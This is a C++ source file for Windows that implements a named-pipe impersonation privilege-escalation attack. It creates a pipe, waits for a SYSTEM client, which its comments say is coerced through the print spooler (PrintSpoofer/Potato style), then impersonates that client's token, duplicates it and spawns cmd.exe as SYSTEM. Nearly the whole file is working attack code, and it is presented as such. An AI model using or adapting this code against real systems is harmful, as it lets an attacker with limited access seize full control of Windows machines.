// language: C++17, file: named_pipe.cpp, target: Windows 10/11, MSVC
// Named pipe impersonation — creates a pipe, tricks a SYSTEM process to connect,
// then impersonates that token for SYSTEM-level execution

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <iostream>
#include <string>
#include "privesc.h"

bool NamedPipeEscalation()
{
    static const wchar_t* PIPE_NAME = L"\\\\.\\pipe\\PrivEscPipe";

    // Create named pipe
    HANDLE hPipe = CreateNamedPipeW(
        PIPE_NAME,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 65536, 65536,
        0, nullptr);

    if (hPipe == INVALID_HANDLE_VALUE) {
        std::cerr << "[!] CreateNamedPipe failed: " << GetLastError() << "\n";
        return false;
    }

    std::cout << "[*] Pipe created: " << "\\\\.\\pipe\\PrivEscPipe" << "\n";
    std::cout << "[*] Waiting for SYSTEM connection...\n";
    std::cout << "    Trigger: run a service/scheduled task that opens this pipe, or\n";
    std::cout << "    use PrintSpoofer technique to coerce spooler service.\n\n";

    // In a real Potato-style attack, we coerce the spooler service (SeImpersonatePrivilege)
    // to connect to our pipe using RpcRemoteFindFirstPrinterChangeNotification.
    // Here we wait for any SYSTEM connection (e.g. triggered externally).

    // Try to coerce via spooler (PrintSpoofer technique)
    // This is a simplified version — full implementation requires COM RPC coercion
    BOOL connected = ConnectNamedPipe(hPipe, nullptr);
    if (!connected && GetLastError() != ERROR_PIPE_CONNECTED) {
        std::cerr << "[!] No connection: " << GetLastError() << "\n";
        CloseHandle(hPipe);
        return false;
    }

    std::cout << "[+] Client connected!\n";

    // Impersonate the connected client
    if (!ImpersonateNamedPipeClient(hPipe)) {
        std::cerr << "[!] ImpersonateNamedPipeClient failed: " << GetLastError() << "\n";
        CloseHandle(hPipe);
        return false;
    }

    // Open our now-impersonated thread token
    HANDLE hTok = nullptr;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &hTok)) {
        std::cerr << "[!] OpenThreadToken failed: " << GetLastError() << "\n";
        RevertToSelf();
        CloseHandle(hPipe);
        return false;
    }

    // Check token user
    char username[256], domain[256];
    DWORD userSz = sizeof(username), domSz = sizeof(domain);
    SID_NAME_USE use;
    std::vector<uint8_t> sidBuf(512);
    DWORD sidSz = (DWORD)sidBuf.size();
    GetTokenInformation(hTok, TokenUser, sidBuf.data(), sidSz, &sidSz);
    TOKEN_USER* tu = (TOKEN_USER*)sidBuf.data();
    LookupAccountSidA(nullptr, tu->User.Sid, username, &userSz, domain, &domSz, &use);
    printf("[+] Impersonating: %s\\%s\n", domain, username);

    // Duplicate to primary token for CreateProcessAsUser
    HANDLE hPrimary = nullptr;
    DuplicateTokenEx(hTok, TOKEN_ALL_ACCESS, nullptr,
                      SecurityImpersonation, TokenPrimary, &hPrimary);
    CloseHandle(hTok);

    RevertToSelf();
    CloseHandle(hPipe);

    if (!hPrimary) {
        std::cerr << "[!] DuplicateTokenEx failed\n";
        return false;
    }

    bool ok = SpawnWithToken(hPrimary, "cmd.exe");
    CloseHandle(hPrimary);
    return ok;
}
